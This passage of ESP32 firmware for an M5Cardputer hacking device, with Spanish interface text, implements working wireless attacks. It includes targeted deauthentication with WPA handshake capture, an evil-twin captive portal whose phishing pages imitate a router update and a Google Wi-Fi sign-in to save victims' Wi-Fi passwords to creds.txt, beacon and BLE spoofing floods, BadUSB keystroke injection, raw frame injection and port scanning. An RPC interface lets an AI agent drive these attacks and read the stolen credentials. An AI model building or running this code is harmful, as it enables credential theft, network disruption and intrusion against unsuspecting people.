        netTag = "HS:" + String(targetEapolCount) + " CH" + String(targetHsChannel);
    } else if (medusaAutoMode) {
        statusCol = C_CYAN;
        netTag = "MEDUSA CH" + String(medusaChannel) + " E:" + String(eapolCapturedCount);
    } else if (evilPortalActive) {
        statusCol = C_YELLOW;
        netTag = "PORTAL:192.168.4.1";
    } else if (wifiConnected) {
        statusCol = C_BRIGHT;
        netTag = WiFi.localIP().toString();
    } else {
        statusCol = C_ACCENT;
        netTag = "OFFLINE/USB";
    }

    M5Cardputer.Display.setTextSize(1);
    M5Cardputer.Display.setTextColor(statusCol, C_DARKBG);
    M5Cardputer.Display.setCursor(4, 5);
    M5Cardputer.Display.print(trunc(netTag, 22));

    String rightStats = sdTag + " " + String(cpu) + "M " + String(bat) + "%";
    int rightX = gW - (rightStats.length() * 6) - 4;
    if (rightX < 138) rightX = 138;
    M5Cardputer.Display.setTextColor((bat <= 20) ? C_RED : C_ACCENT, C_DARKBG);
    M5Cardputer.Display.setCursor(rightX, 5);
    M5Cardputer.Display.print(rightStats);
}

void drawInputBar(String p) {
    M5Cardputer.Display.drawLine(0, gH - 27, gW, gH - 27, C_DIM);
    M5Cardputer.Display.setTextColor(C_ACCENT, C_BG);
    M5Cardputer.Display.setCursor(4, gH - 20);
    String d = p + inputBuffer + "_";
    int mc = maxCharsForWidth();
    if ((int)d.length() > mc) d = d.substring(d.length() - mc);
    M5Cardputer.Display.print(d);
}

void drawList(const String& title, std::vector<String>& items, int sel, const String& footer = "`=Volver [;=Arriba .=Abajo]") {
    M5Cardputer.Display.fillScreen(C_BG); 
    drawStatusbar();
    M5Cardputer.Display.setTextColor(C_BRIGHT, C_BG);
    M5Cardputer.Display.setCursor(4, 21);
    M5Cardputer.Display.print(trunc(title, maxCharsForWidth()));
    
    int off = (sel >= 4) ? sel - 3 : 0;
    for (int i = 0; i < 5 && (i + off) < (int)items.size(); i++) {
        int idx = i + off, y = 35 + i * 14;
        if (idx == sel) { 
            M5Cardputer.Display.fillRect(0, y - 2, gW, 13, C_DARKBG);
            M5Cardputer.Display.setTextColor(C_BRIGHT, C_DARKBG); 
        }
        else M5Cardputer.Display.setTextColor(C_PRIMARY, C_BG);
        
        M5Cardputer.Display.setCursor(4, y);
        M5Cardputer.Display.print(trunc(items[idx], maxCharsForWidth()));
    }
    drawInputBar(footer);
}

void drawWrappedResponse(String text) {
    M5Cardputer.Display.fillScreen(C_BG); 
    drawStatusbar();
    M5Cardputer.Display.setTextColor(C_PRIMARY, C_BG);
    M5Cardputer.Display.setTextSize(1);
    
    int mc = maxCharsForWidth();
    std::vector<String> lines; String cur = "";
    for (size_t i = 0; i < text.length(); i++) {
        char c = text.charAt(i);
        if (c == '\n') { lines.push_back(cur); cur = ""; }
        else { cur += c; if ((int)cur.length() >= mc) { lines.push_back(cur); cur = ""; } }
    }
    if (cur.length()) lines.push_back(cur);

    int visible = max(1, (gH - 52) / 12);
    if (responseScrollLine > (int)lines.size() - visible) responseScrollLine = max(0, (int)lines.size() - visible);
    
    for (int i = 0; i < visible && (i + responseScrollLine) < (int)lines.size(); i++) {
        M5Cardputer.Display.setCursor(4, 22 + i * 12);
        M5Cardputer.Display.print(lines[i + responseScrollLine]);
    }
    drawInputBar("[`=Menu ;/.=Scroll]");
}

void drawMedusaDashboard() {
    M5Cardputer.Display.fillScreen(C_BG);
    drawStatusbar();

    drawCyberMedusaIcon(44, 56, 0.82f, millis() * 0.006f);
    M5Cardputer.Display.drawLine(88, 20, 88, gH - 29, C_DIM);

    M5Cardputer.Display.setTextSize(1);
    M5Cardputer.Display.setTextColor(medusaAutoMode ? C_CYAN : C_BRIGHT, C_BG);
    M5Cardputer.Display.setCursor(93, 22);
    M5Cardputer.Display.print(String(medusaAutoMode ? "[AGENT:ON]" : "[STANDBY]") + " L" + String(medusaLevel));

    M5Cardputer.Display.setTextColor(C_PRIMARY, C_BG);
    M5Cardputer.Display.setCursor(93, 34);
    M5Cardputer.Display.print("CH:" + String(medusaChannel) + " EAPOL:" + String(eapolCapturedCount) + " D:" + String(deauthDetectedCount));

    M5Cardputer.Display.drawLine(92, 45, gW - 4, 45, C_DIM);

    M5Cardputer.Display.setTextColor(C_ACCENT, C_BG);
    String chatPreview = aiDecisionNote;
    for (int row = 0; row < 4; row++) {
        int startPos = row * 24;
        if (startPos >= (int)chatPreview.length()) break;
        M5Cardputer.Display.setCursor(93, 49 + (row * 12));
        M5Cardputer.Display.print(chatPreview.substring(startPos, min((int)chatPreview.length(), startPos + 24)));
    }

    drawInputBar("[Enter=Agent C=Chat `=Menu]");
}

void drawTargetedHandshakeScreen() {
    M5Cardputer.Display.fillScreen(C_BG);
    drawStatusbar();
    M5Cardputer.Display.setTextColor(C_RED, C_BG);
    M5Cardputer.Display.setTextSize(1);
    M5Cardputer.Display.setCursor(6, 22);
    M5Cardputer.Display.print("[ ATAQUE DEAUTH + CAPTURA EAPOL ]");

    M5Cardputer.Display.setTextColor(C_BRIGHT, C_BG);
    M5Cardputer.Display.setCursor(6, 38);
    M5Cardputer.Display.print(trunc("Target: " + targetHsSsid, maxCharsForWidth()));

    M5Cardputer.Display.setTextColor(C_PRIMARY, C_BG);
    M5Cardputer.Display.setCursor(6, 52);
    M5Cardputer.Display.print("Canal: " + String(targetHsChannel) + " | Beacon: " + String(targetBeaconSaved ? "OK" : "Buscando..."));

    M5Cardputer.Display.setTextColor(targetEapolCount >= 2 ? C_CYAN : C_YELLOW, C_BG);
    M5Cardputer.Display.setTextSize(2);
    M5Cardputer.Display.setCursor(6, 68);
    M5Cardputer.Display.print("EAPOL: " + String(targetEapolCount) + "/4");

    M5Cardputer.Display.setTextSize(1);
    drawInputBar("[Enter/` = Guardar y Salir]");
}

// --- TARGETED HANDSHAKE SCANNER ---
void scanTargetsForHandshake() {
    stopAllRadioAttacks();
    M5Cardputer.Display.fillScreen(C_BG); drawStatusbar();
    M5Cardputer.Display.setTextColor(C_BRIGHT, C_BG);
    M5Cardputer.Display.setCursor(4, 45);
    M5Cardputer.Display.print("Escaneando APs para ataque...");

    hsTargets.clear();
    hsTargetLabels.clear();
    WiFi.mode(WIFI_STA);
    WiFi.disconnect(false);
    delay(100);
    int n = WiFi.scanNetworks(false, true);
    for (int i = 0; i < n; i++) {
        ApTargetInfo info;
        info.ssid = WiFi.SSID(i).length() ? WiFi.SSID(i) : "<Oculta>";
        memcpy(info.bssid, WiFi.BSSID(i), 6);
        info.bssidStr = WiFi.BSSIDstr(i);
        info.channel = WiFi.channel(i);
        info.rssi = WiFi.RSSI(i);
        hsTargets.push_back(info);
        hsTargetLabels.push_back(info.ssid + " [CH" + String(info.channel) + "] " + String(info.rssi) + "dB");
    }
    WiFi.scanDelete();
    if (hsTargets.empty()) {
        setOut("[!] No se encontraron redes objetivo.");
        return;
    }
    hsTargetIndex = 0;
    st = ST_HS_TARGET_SCAN;
    drawUI();
}

// --- EVIL PORTAL SD HTML SELECTOR ---
void ensureDefaultPortalTemplates() {
    if (!sdMounted) return;
    if (!SD.exists("/portals")) SD.mkdir("/portals");
    if (!SD.exists("/portals/default.html")) {
        File f = SD.open("/portals/default.html", FILE_WRITE);
        if (f) {
            f.print("<html><head><meta name='viewport' content='width=device-width,initial-scale=1'><title>Router Security</title></head><body style='font-family:sans-serif;text-align:center;padding:30px;background:#111;color:#0f0;'><h2>Router Firmware Update</h2><p>Enter Wi-Fi WPA2 Password to continue:</p><form action='/login' method='POST'><input type='password' name='password' style='padding:10px;width:85%;' placeholder='Wi-Fi Password' required><br><br><input type='submit' style='padding:10px 25px;background:#0f0;color:#000;border:none;font-weight:bold;' value='Connect'></form></body></html>");
            f.close();
        }
    }
    if (!SD.exists("/portals/google_wifi.html")) {
        File f = SD.open("/portals/google_wifi.html", FILE_WRITE);
        if (f) {
            f.print("<html><head><meta name='viewport' content='width=device-width,initial-scale=1'><title>Sign in - Wi-Fi</title></head><body style='font-family:Arial,sans-serif;text-align:center;padding:40px;background:#fff;color:#202124;'><h2 style='color:#1a73e8;'>Sign in to Wi-Fi</h2><p>Session expired. Re-enter network key:</p><form action='/login' method='POST'><input type='password' name='password' style='padding:12px;width:80%;border:1px solid #dadce0;border-radius:4px;' placeholder='Network password' required><br><br><input type='submit' style='padding:10px 24px;background:#1a73e8;color:#fff;border:none;border-radius:4px;font-weight:bold;' value='Next'></form></body></html>");
            f.close();
        }
    }
}

void openPortalHtmlSelector(String chosenSsid) {
    pendingPortalSsid = chosenSsid.length() ? chosenSsid : "Free_WiFi_5G";
    portalHtmlFiles.clear();
    if (sdMounted) {
        ensureDefaultPortalTemplates();
        File root = SD.open("/portals");
        if (root && root.isDirectory()) {
            File file = root.openNextFile();
            while (file) {
                String fn = String(file.name());
                if (!file.isDirectory() && (fn.endsWith(".html") || fn.endsWith(".htm"))) {
                    int slash = fn.lastIndexOf('/');
                    if (slash >= 0) fn = fn.substring(slash + 1);
                    portalHtmlFiles.push_back(fn);
                }
                file = root.openNextFile();
            }
        }
    }
    if (portalHtmlFiles.empty()) {
        portalHtmlFiles.push_back("BUILTIN_DEFAULT.html");
    }
    portalHtmlIndex = 0;
    st = ST_PORTAL_HTML_LIST;
    drawUI();
}

String startEvilPortalFromSdTemplate(String customSsid, String htmlFilename) {
    String htmlContent = "";
    if (sdMounted && htmlFilename != "BUILTIN_DEFAULT.html") {
        String fullPath = "/portals/" + htmlFilename;
        if (SD.exists(fullPath.c_str())) {
            File f = SD.open(fullPath.c_str(), FILE_READ);
            if (f) {
                htmlContent = f.readString();
                f.close();
            }
        }
    }
    return startEvilPortalWithSsid(customSsid, htmlContent);
}

// --- IR SD LIBRARY LOADER & REPLAYER ---
void loadSavedIrCodesFromSD() {
    irSavedLabels.clear();
    irSavedRawLines.clear();
    if (!sdMounted) { setOut("[!] Tarjeta microSD no detectada."); return; }
    if (!SD.exists("/captures/ir_codes.txt")) { setOut("[!] No existe /captures/ir_codes.txt"); return; }
    File f = SD.open("/captures/ir_codes.txt", FILE_READ);
    if (!f) { setOut("[!] Error al abrir ir_codes.txt"); return; }
    int count = 0;
    while (f.available()) {
        String line = f.readStringUntil('\n');
        line.trim();
        if (line.length() > 2) {
            count++;
            irSavedRawLines.push_back(line);
            irSavedLabels.push_back(String(count) + ". " + line);
        }
    }
    f.close();
    if (irSavedRawLines.empty()) { setOut("[!] ir_codes.txt esta vacio."); return; }
    irListIndex = 0;
    st = ST_IR_LIST;
    drawUI();
}

void emitSelectedIrFromList(int idx) {
    if (idx < 0 || idx >= (int)irSavedRawLines.size()) return;
    String entry = irSavedRawLines[idx];
    decode_type_t proto = NEC;
    String hexPart = entry;
    int sep = entry.indexOf(':');
    if (sep > 0) {
        proto = parseIrProtocol(entry.substring(0, sep));
        hexPart = entry.substring(sep + 1);
    }
    hexPart.trim();
    uint64_t code = strtoull(hexPart.c_str(), NULL, 16);
    lastCapturedIrProto = proto;
    lastCapturedIrCode = code;

    irsend.begin();
    irsend.send(proto, code, 32);
    M5Cardputer.Speaker.tone(1800, 60);
    M5Cardputer.Display.fillRect(0, gH - 27, gW, 27, C_BG);
    drawInputBar("TX OK: " + typeToString(proto) + " 0x" + uint64ToString(code, 16));
}

// --- SMART AUTONOMOUS EVIL TWIN & CUSTOM EVIL PORTAL ---
String smartEvilTwinAuto() {
    stopAllRadioAttacks();
    M5Cardputer.Display.fillScreen(C_BG); drawStatusbar();
    M5Cardputer.Display.setTextColor(C_BRIGHT, C_BG);
    M5Cardputer.Display.setCursor(4, 45);
    M5Cardputer.Display.print("IA analizando mejor objetivo AP...");
    
    WiFi.mode(WIFI_STA);
    WiFi.disconnect(false);
    delay(100);
    int n = WiFi.scanNetworks(false, false);
    String bestSsid = "Free_Airport_WiFi";
    int bestRssi = -120;
    for (int i = 0; i < n; i++) {
        if (WiFi.SSID(i).length() > 0 && WiFi.RSSI(i) > bestRssi) {
            bestRssi = WiFi.RSSI(i);
            bestSsid = WiFi.SSID(i);
        }
    }
    WiFi.scanDelete();
    return startEvilPortalWithSsid(bestSsid, "");
}

String startEvilPortalWithSsid(String customSsid, String customHtml) {
    if (!customSsid.length()) customSsid = "Free_WiFi_Portal";
    stopAllRadioAttacks();
    WiFi.mode(WIFI_AP);
    WiFi.softAP(customSsid.c_str(), "");
    delay(100);
    IPAddress apIP = WiFi.softAPIP();
    dnsServer.start(53, "*", apIP);
    
    static String portalHtml;
    if (customHtml.length() > 10) {
        portalHtml = customHtml;
    } else {
        portalHtml = "<html><head><meta name='viewport' content='width=device-width,initial-scale=1'><title>" + customSsid + "</title></head><body style='font-family:sans-serif;text-align:center;padding:30px;background:#111;color:#0f0;'><h2>" + customSsid + " - Security Check</h2><p>Enter WPA2 Key to restore connection:</p><form action='/login' method='POST'><input type='password' name='password' style='padding:10px;width:80%;' placeholder='Wi-Fi Password' required><br><br><input type='submit' style='padding:10px 25px;background:#0f0;color:#000;border:none;font-weight:bold;' value='Verify'></form></body></html>";
    }

    server.on("/", HTTP_GET, []() { server.send(200, "text/html", portalHtml); });
    server.onNotFound([]() {
        server.sendHeader("Location", "http://192.168.4.1/", true);
        server.send(302, "text/plain", "");
    });
    server.on("/login", HTTP_POST, []() {
        String pass = server.arg("password");
        if (!pass.length() && server.args() > 0) pass = server.arg(0);
        if (sdMounted) {
            if (!SD.exists("/captures")) SD.mkdir("/captures");
            File f = SD.open("/captures/creds.txt", FILE_APPEND);
            if (f) { f.println("SSID:" + WiFi.softAPSSID() + " | Pass:" + pass); f.close(); }
        }
        agentMood = "EXCITADO";
        server.send(200, "text/html", "<html><body style='background:#111;color:#0f0;text-align:center;padding-top:40px;'><h3>Verified. Reconnecting...</h3></body></html>");
    });
    server.begin();
    evilPortalActive = true;
    agentMood = "CAZA";
    return "[+] EVIL PORTAL + DNS ACTIVO!\nSSID: " + customSsid + "\nIP: " + apIP.toString() + "\nCreds -> /captures/creds.txt";
}

// --- OTHER TACTICAL & OSINT TOOLS ---
String toggleBeaconFlood() {
    beaconFloodActive = !beaconFloodActive;
    if (beaconFloodActive) {
        stopMedusaEngine();
        stopTargetedHandshakeCapture();
        WiFi.mode(WIFI_AP);
        WiFi.softAP("Tactical_Node_5G", "12345678", 1, 1);
        agentMood = "CAZA";
        return "[+] Beacon Flood ACTIVO!\nInyectando tramas 802.11 crudos.";
    } else {
        WiFi.softAPdisconnect(true);
        agentMood = "IDLE";
        setRgbLed(0, 0, 0);
        return "[-] Beacon Flood DETENIDO.";
    }
}

String toggleBleFlood() {
    bleFloodActive = !bleFloodActive;
    if (bleFloodActive) {
        BLEDevice::init("AirPods-Pro-Gen2");
        BLEAdvertising *pAdv = BLEDevice::getAdvertising();
        BLEAdvertisementData advData;
        uint8_t applePayload[] = {0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x07, 0x02, 0x20, 0x75, 0xAA, 0x30, 0x01, 0x00, 0x00, 0x45};
        advData.addData(std::string((char*)applePayload, sizeof(applePayload)));
        pAdv->setAdvertisementData(advData);
        pAdv->start();
        agentMood = "CAZA";
        return "[+] BLE Proximity Flood ACTIVO!";
    } else {
        BLEDevice::getAdvertising()->stop();
        BLEDevice::deinit(false);
        agentMood = "IDLE";
        setRgbLed(0, 0, 0);
        return "[-] BLE Flood DETENIDO.";
    }
}

String executeBadUsbPayload(String cmdText) {
    setRgbLed(50, 0, 0);
    String res = rpcCall("badusb", cmdText);
    setRgbLed(0, 0, 0);
    return "[+] BadUSB BLE HID Ejecutado:\n> " + cmdText + "\n" + res;
}

String nativeIrCapture() {
    setRgbLed(45, 35, 0);
    M5Cardputer.Display.fillScreen(C_BG); drawStatusbar();
    M5Cardputer.Display.setTextColor(C_BRIGHT, C_BG);
    M5Cardputer.Display.setCursor(4, 45);
    M5Cardputer.Display.print("Apunta control IR a Grove G1 (6s)...");
    irrecv.enableIRIn();
    unsigned long start = millis();
    String out = "Timeout: Sin trama IR.";
    while (millis() - start < 6000) {
        if (irrecv.decode(&irResults)) {
            lastCapturedIrCode = irResults.value;
            lastCapturedIrProto = irResults.decode_type;
            out = "[+] IR Capturado!\nProto: " + typeToString(lastCapturedIrProto) +
                  "\nHex: 0x" + uint64ToString(lastCapturedIrCode, 16);
            if (sdMounted) {
                if (!SD.exists("/captures")) SD.mkdir("/captures");
                File f = SD.open("/captures/ir_codes.txt", FILE_APPEND);
                if (f) { f.println(typeToString(lastCapturedIrProto) + ":0x" + uint64ToString(lastCapturedIrCode, 16)); f.close(); }
            }
            irrecv.resume(); break;
        }
        delay(10);
    }
    irrecv.disableIRIn();
    setRgbLed(0, 0, 0);
    return out;
}

String nativeIrTransmit() {
    setRgbLed(0, 40, 50);
    irsend.begin();
    irsend.send(lastCapturedIrProto, lastCapturedIrCode, 32);
    delay(80);
    setRgbLed(0, 0, 0);
    return "[+] IR Emitido (GPIO 44)!\nProto: " + typeToString(lastCapturedIrProto) + "\nCode: 0x" + uint64ToString(lastCapturedIrCode, 16);
}

String osintWifiFootprint() {
    setRgbLed(50, 0, 0);
    stopAllRadioAttacks();
    WiFi.mode(WIFI_STA);
    int n = WiFi.scanNetworks(false, true);
    setRgbLed(0, 0, 0);
    if (n <= 0) return "[OSINT] Sin redes detectadas.";
    String out = "[OSINT] Espectro Wi-Fi (" + String(n) + "):\n";
    if (sdMounted) {
        if (!SD.exists("/osint")) SD.mkdir("/osint");
        File f = SD.open("/osint/wifi_footprint.csv", FILE_WRITE);
        if (f) {
            f.println("SSID,BSSID,RSSI,Channel,Encryption");
            for (int i = 0; i < n; i++) {
                f.println(WiFi.SSID(i) + "," + WiFi.BSSIDstr(i) + "," + String(WiFi.RSSI(i)) + "," + String(WiFi.channel(i)) + "," + String(WiFi.encryptionType(i)));
            }
            f.close();
        }
    }
    for (int i = 0; i < n && i < 12; i++) {
        out += String(i + 1) + ". " + (WiFi.SSID(i).length() ? WiFi.SSID(i) : "<Oculta>") + " [CH" + String(WiFi.channel(i)) + "] " + String(WiFi.RSSI(i)) + "dB\n";
    }
    out += "\n[+] Exportado: /osint/wifi_footprint.csv";
    return out;
}

String osintBleFootprint(int sec) {
    setRgbLed(50, 0, 0);
    M5Cardputer.Display.fillScreen(C_BG); drawStatusbar();
    M5Cardputer.Display.setTextColor(C_BRIGHT, C_BG);
    M5Cardputer.Display.setCursor(4, 45);
    M5Cardputer.Display.print("Escaneando BLE (" + String(sec) + "s)...");
    
    BLEDevice::init("OSINT-Scanner");
    BLEScan* pBLEScan = BLEDevice::getScan();
    pBLEScan->setActiveScan(true); pBLEScan->setInterval(100); pBLEScan->setWindow(99);
    BLEScanResults found = pBLEScan->start(sec, false);
    int count = found.getCount();
    String out = "[OSINT] Dispositivos BLE (" + String(count) + "):\n";
    if (sdMounted) {
        if (!SD.exists("/osint")) SD.mkdir("/osint");
        File f = SD.open("/osint/ble_footprint.csv", FILE_WRITE);
        if (f) {
            f.println("Name,Address,RSSI");
            for (int i = 0; i < count; i++) {
                BLEAdvertisedDevice dev = found.getDevice(i);
                f.println(String(dev.haveName() ? dev.getName().c_str() : "N/A") + "," + String(dev.getAddress().toString().c_str()) + "," + String(dev.getRSSI()));
            }
            f.close();
        }
    }
    for (int i = 0; i < count && i < 12; i++) {
        BLEAdvertisedDevice dev = found.getDevice(i);
        String name = dev.haveName() ? String(dev.getName().c_str()) : "Desconocido";
        out += String(i + 1) + ". " + name + " [" + String(dev.getAddress().toString().c_str()) + "]\n";
    }
    pBLEScan->clearResults(); BLEDevice::deinit(false);
    out += "\n[+] Exportado: /osint/ble_footprint.csv";
    setRgbLed(0, 0, 0);
    return out;
}

String osintTcpPortScan(String targetIP) {
    if (!wifiConnected) return "[!] Conecta Wi-Fi primero.";
    setRgbLed(50, 0, 0);
    M5Cardputer.Display.fillScreen(C_BG); drawStatusbar();
    M5Cardputer.Display.setTextColor(C_BRIGHT, C_BG);
    M5Cardputer.Display.setCursor(4, 45);
    M5Cardputer.Display.print("TCP Scan -> " + targetIP + "...");
    
    int commonPorts[] = {21, 22, 23, 53, 80, 443, 445, 3389, 5000, 5001, 8080, 20128};
    String out = "[TCP Scan: " + targetIP + "]\n";
    int openCount = 0;
    WiFiClient client;
    for (int p : commonPorts) {
        if (client.connect(targetIP.c_str(), p, 250)) {
            out += "[+] Puerto " + String(p) + "/TCP ABIERTO\n";
            openCount++;
            client.stop();
        }
    }
    if (openCount == 0) out += "[-] Sin puertos comunes abiertos.";
    setRgbLed(0, 0, 0);
    return out;
}

// --- UNIVERSAL HARDWARE RPC DISPATCHER ---
String executeHardwareRpc(const String& action, JsonObject params) {
    setRgbLed(0, 40, 50);
    String result = "";

    if (action == "led.set") {
        uint8_t r = params["r"] | 0, g = params["g"] | 0, b = params["b"] | 0;
        setRgbLed(r, g, b);
        return "RGB LED (" + String(r) + "," + String(g) + "," + String(b) + ")";
    } else if (action == "buzzer.tone") {
        int freq = params["freq"] | 1000, dur = params["dur"] | 150;
        M5Cardputer.Speaker.tone(freq, dur);
        result = "Tone " + String(freq) + "Hz";
    } else if (action == "screen.print") {
        setOut(params["text"] | "");
        result = "Screen updated";
    } else if (action == "gpio.set") {
        int pin = params["pin"] | 0, val = params["val"] | 0;
        pinMode(pin, OUTPUT); digitalWrite(pin, val);
        result = "GPIO " + String(pin) + " = " + String(val);
    } else if (action == "i2c.scan") {
        Wire.begin(GROVE_SDA_PIN, GROVE_SCL_PIN); String found = "";
        for (byte addr = 1; addr < 127; addr++) {
            Wire.beginTransmission(addr);
            if (Wire.endTransmission() == 0) found += "0x" + String(addr, HEX) + " ";
        }
        result = found.length() ? "I2C: " + found : "No I2C";
    } else if (action == "ir.send") {
        String hexStr = params["code"] | "0x20DF10EF";
        decode_type_t proto = parseIrProtocol(params["proto"] | "NEC");
        uint64_t code = strtoull(hexStr.c_str(), NULL, 16);
        irsend.begin(); irsend.send(proto, code, 32);
        result = "IR Sent (" + typeToString(proto) + "): " + hexStr;
    } else if (action == "badusb.type") {
        result = executeBadUsbPayload(params["cmd"] | "");
    } else if (action == "porkchop.start") {
        startMedusaEngine();
        return "Porkchop STARTED";
    } else if (action == "porkchop.stop") {
        stopMedusaEngine();
        return "Porkchop STOPPED | EAPOL: " + String(eapolCapturedCount);
    } else if (action == "handshake.target") {
        ApTargetInfo t;
        t.ssid = params["ssid"] | "Target";
        t.channel = params["ch"] | 1;
        String bssidHex = params["bssid"] | "FF:FF:FF:FF:FF:FF";
        hexStringToBytes(bssidHex, t.bssid, 6);
        startTargetedHandshakeCapture(t);
        return "TARGETED_HS_STARTED:" + t.ssid + "_CH" + String(t.channel);
    } else if (action == "handshake.stop") {
        uint32_t captured = targetEapolCount;
        stopTargetedHandshakeCapture();
        return "TARGETED_HS_STOPPED_EAPOL:" + String(captured);
    } else if (action == "wifi.scan_json") {
        stopAllRadioAttacks();
        WiFi.mode(WIFI_STA);
        int n = WiFi.scanNetworks(false, true);
        JsonDocument doc;
        JsonArray arr = doc.to<JsonArray>();
        for (int i = 0; i < n && i < 15; i++) {
            JsonObject o = arr.add<JsonObject>();
            o["ssid"] = WiFi.SSID(i);
            o["bssid"] = WiFi.BSSIDstr(i);
            o["rssi"] = WiFi.RSSI(i);
            o["ch"] = WiFi.channel(i);
            o["enc"] = WiFi.encryptionType(i);
        }
        WiFi.scanDelete();
        serializeJson(doc, result);
    } else if (action == "wifi.raw_tx") {
        String hexFrame = params["hex"] | "";
        int ch = params["ch"] | 1;
        uint8_t rawBuf[256];
        size_t flen = hexStringToBytes(hexFrame, rawBuf, sizeof(rawBuf));
        if (flen < 10) { setRgbLed(0,0,0); return "INVALID_HEX_FRAME"; }
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
        esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, rawBuf, flen, false);
        result = "RAW_TX_LEN:" + String(flen) + "_ERR:" + String(err);
    } else if (action == "ble.raw_adv") {
        String hexAdv = params["hex"] | "";
        uint8_t advBuf[31];
        size_t alen = hexStringToBytes(hexAdv, advBuf, sizeof(advBuf));
        BLEDevice::init("AI-Dynamic-Node");
        BLEAdvertising *pAdv = BLEDevice::getAdvertising();
        BLEAdvertisementData advData;
        advData.addData(std::string((char*)advBuf, alen));
        pAdv->setAdvertisementData(advData);
        pAdv->start();
        result = "BLE_ADV_STARTED_LEN:" + String(alen);
    } else if (action == "evilportal.start") {
        String htmlFile = params["html_file"] | "";
        if (htmlFile.length()) return startEvilPortalFromSdTemplate(params["ssid"] | "Free_WiFi", htmlFile);
        return startEvilPortalWithSsid(params["ssid"] | "Free_WiFi", params["html"] | "");
    } else if (action == "sd.list") {
        if (!sdMounted) { setRgbLed(0,0,0); return "NO_SD"; }
        String dirPath = params["dir"] | "/captures";
        File root = SD.open(dirPath.c_str());
        if (!root || !root.isDirectory()) { setRgbLed(0,0,0); return "DIR_NOT_FOUND"; }
        String files = "";
        File file = root.openNextFile();
        while (file) {
            files += String(file.name()) + " (" + String(file.size()) + "B); ";
            file = root.openNextFile();
        }
        result = files.length() ? files : "EMPTY_DIR";
    } else if (action == "sd.read") {
        if (!sdMounted) { setRgbLed(0,0,0); return "NO_SD"; }
        String fpath = params["path"] | "/captures/creds.txt";
        if (!SD.exists(fpath.c_str())) { setRgbLed(0,0,0); return "FILE_NOT_FOUND"; }
        File f = SD.open(fpath.c_str(), FILE_READ);
        result = f.readString();
        f.close();
    } else if (action == "sd.write") {
        if (!sdMounted) { setRgbLed(0,0,0); return "NO_SD"; }
        String fpath = params["path"] | "/osint/ai_note.txt";
        String data = params["data"] | "";
        File f = SD.open(fpath.c_str(), FILE_WRITE);
        if (!f) { setRgbLed(0,0,0); return "WRITE_ERROR"; }
        f.print(data); f.close();
        result = "WRITTEN_OK:" + fpath;
    } else if (action == "cpu.freq") {
        int mhz = params["mhz"] | 240;
        setCpuFrequencyMhz(mhz);
        result = "CPU:" + String(getCpuFrequencyMhz()) + "MHz";
    } else if (action == "battery.status") {
        result = "Bat:" + String(M5Cardputer.Power.getBatteryVoltage() / 1000.0) + "V (" + String(M5Cardputer.Power.getBatteryLevel()) + "%) | Heap:" + String(ESP.getFreeHeap()/1024) + "KB";
    } else {
        String paramsStr; serializeJson(params, paramsStr);
        result = rpcCall(action, paramsStr);
    }

    if (!medusaAutoMode && !targetedHsMode && !evilPortalActive && !beaconFloodActive && !bleFloodActive) {
        setRgbLed(0, 0, 0);
    }
    return result;
}

void handleSlaveRpc() {
    String body = slaveServer.arg("plain"); JsonDocument doc;
    if (deserializeJson(doc, body)) { slaveServer.send(400, "application/json", "{\"error\":\"Invalid JSON\"}"); return; }
    String action = doc["action"] | ""; JsonObject params = doc["params"];
    JsonDocument res; res["ok"] = true;
    res["result"] = executeHardwareRpc(action, params);
    String output; serializeJson(res, output);
    slaveServer.send(200, "application/json", output);
}

void handleSerialMaster() {
    if (!Serial.available()) return;
    String line = Serial.readStringUntil('\n');
    line.trim();
    if (!line.startsWith("{")) return;
    JsonDocument doc;
    if (deserializeJson(doc, line)) return;
    String action = doc["action"] | "";
    if (!action.length()) return;
    JsonObject params = doc["params"];
    JsonDocument res; res["ok"] = true;
    res["result"] = executeHardwareRpc(action, params);
    String out; serializeJson(res, out);
    Serial.println(out);
}

void startSlaveServer(bool apMode) {
    stopAllRadioAttacks();
    if (apMode) {
        WiFi.mode(WIFI_AP); WiFi.softAP("CyberTamagotchi-RPC", "matrix123");
        setOut("AP Esclavo RPC Activo:\nSSID: CyberTamagotchi-RPC\nIP: 192.168.4.1:5001\nListo para 9Router / ia_cli");
    } else setOut("Modo Esclavo RPC en:\n" + WiFi.localIP().toString() + ":5001\nUSB Serial: 115200 baud");
    slaveModeActive = true;
}

void scanWifiNetworksForConnect() {
    stopAllRadioAttacks();
    M5Cardputer.Display.fillScreen(C_BG); drawStatusbar();
    M5Cardputer.Display.setTextColor(C_BRIGHT, C_BG);
    M5Cardputer.Display.setCursor(4, 45);
    M5Cardputer.Display.print("Escaneando redes Wi-Fi...");
    scannedSSIDs.clear(); scannedWifiLabels.clear();
    WiFi.mode(WIFI_STA); WiFi.disconnect(false); delay(100);
    int n = WiFi.scanNetworks(false, true);
    if (n <= 0) { scannedSSIDs.push_back(""); scannedWifiLabels.push_back("No se encontraron redes"); }
    else {
        for (int i = 0; i < n; ++i) {
            String ssid = WiFi.SSID(i).length() ? WiFi.SSID(i) : "<Red Oculta>";
            bool open = (WiFi.encryptionType(i) == WIFI_AUTH_OPEN);
            scannedSSIDs.push_back(ssid);
            scannedWifiLabels.push_back(ssid + " (" + String(WiFi.RSSI(i)) + "dB)" + (open ? " [OPEN]" : ""));
        }
    }
    WiFi.scanDelete(); wifiListIndex = 0; st = ST_WIFI_SCAN; drawUI();
}


void fetchBridgeInfo() {
    if (!wifiConnected) { setOut("[!] Requiere Wi-Fi."); return; }
    WiFiClient client; HTTPClient http;
    http.begin(client, "http://" + serverIP + ":" + String(serverPort) + "/info");
    http.setTimeout(10000);
    int code = http.GET();
    if (code == 200) {
        JsonDocument doc;
        if (!deserializeJson(doc, http.getString())) {
            setOut("[ESTADO DEL BRIDGE]\n" + doc["response"].as<String>() + "\nIP Mac: " + serverIP);
        }
    } else {
        setOut("Error Info HTTP: " + String(code) + "\nIP: " + serverIP);
    }
    http.end();
}

void fetchCliLogs() {
    if (!wifiConnected) { setOut("[!] Requiere Wi-Fi."); return; }
    WiFiClient client; HTTPClient http;
    http.begin(client, "http://" + serverIP + ":" + String(serverPort) + "/cli/logs");
    http.setTimeout(15000);
    int code = http.GET();
    if (code == 200) {
        JsonDocument doc;
        if (!deserializeJson(doc, http.getString())) {
            setOut("[MONITOR ia_cli LIVE]\n" + doc["logs"].as<String>());
        }
    } else {
        setOut("Error Monitor HTTP: " + String(code));
    }
    http.end();
}

// --- MAIN UI ROUTER ---
void drawUI() {
